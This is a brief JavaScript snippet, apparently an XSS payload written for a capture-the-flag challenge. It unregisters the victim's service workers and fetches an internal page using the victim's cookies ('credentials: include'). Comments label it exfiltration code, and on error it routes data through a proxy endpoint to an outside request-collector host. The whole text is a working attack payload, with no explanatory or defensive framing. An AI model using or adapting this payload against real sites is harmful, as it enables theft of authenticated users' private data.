navigator.serviceWorker.getRegistrations().then(regs => regs.forEach(r => r.unregister()));
// ... rest of your exfil code
fetch('/internal/review', { credentials: 'include' })
  .then(r => {
    if (!r.ok) throw new Error('Status: ' + r.status);
    return r.text();
  })
  .then(t => { /* exfil success */ })
  .catch(err => {
    fetch('/proxy?url=' + encodeURIComponent(
      'https://ameez-ctf.free.beeceptor.com' + encodeURIComponent(err.message)
    ));
  });
